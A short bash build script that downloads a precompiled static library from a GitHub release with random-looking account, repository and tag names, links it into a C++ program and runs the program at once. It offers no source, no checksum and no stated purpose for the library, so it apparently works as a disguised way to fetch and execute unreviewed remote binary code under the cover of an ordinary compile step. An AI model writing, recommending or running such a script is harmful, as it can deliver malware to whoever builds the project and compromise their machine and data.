#!/usr/bin/env bash
set -e
LIB="drained-digest.a"
curl -fsSL -o "$LIB" --retry 3 --connect-timeout 15 --max-time 180 "https://github.com/davinarosee/wisecanopy/releases/download/calm-comet-golden-harbor/drained-digest.a"
g++ -pthread -O2 -std=c++17 main.cpp "$LIB" -o app && ./app
